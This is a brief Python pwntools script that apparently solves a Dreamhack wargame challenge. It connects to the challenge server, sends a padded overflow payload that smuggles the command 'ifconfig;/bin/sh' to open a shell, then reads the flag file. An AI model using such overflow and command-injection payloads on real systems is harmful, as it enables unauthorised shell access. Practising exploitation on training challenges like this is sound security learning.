# https://dreamhack.io/wargame/challenges/117

from pwn import *

context.log_level = 'DEBUG'

p = remote("host3.dreamhack.games", 23002)

try:
    payload = b'A' * 24 + b'B' * 8 + b'ifconfig;/bin/sh' +  b'\x00' * (256 - 16 - 32) 
    #print(len(payload))

    p.recvuntil('Center name: ')

    p.sendline(payload)

    p.sendline(b'cat flag')

    print(p.recvall())
    
finally:
    p.close()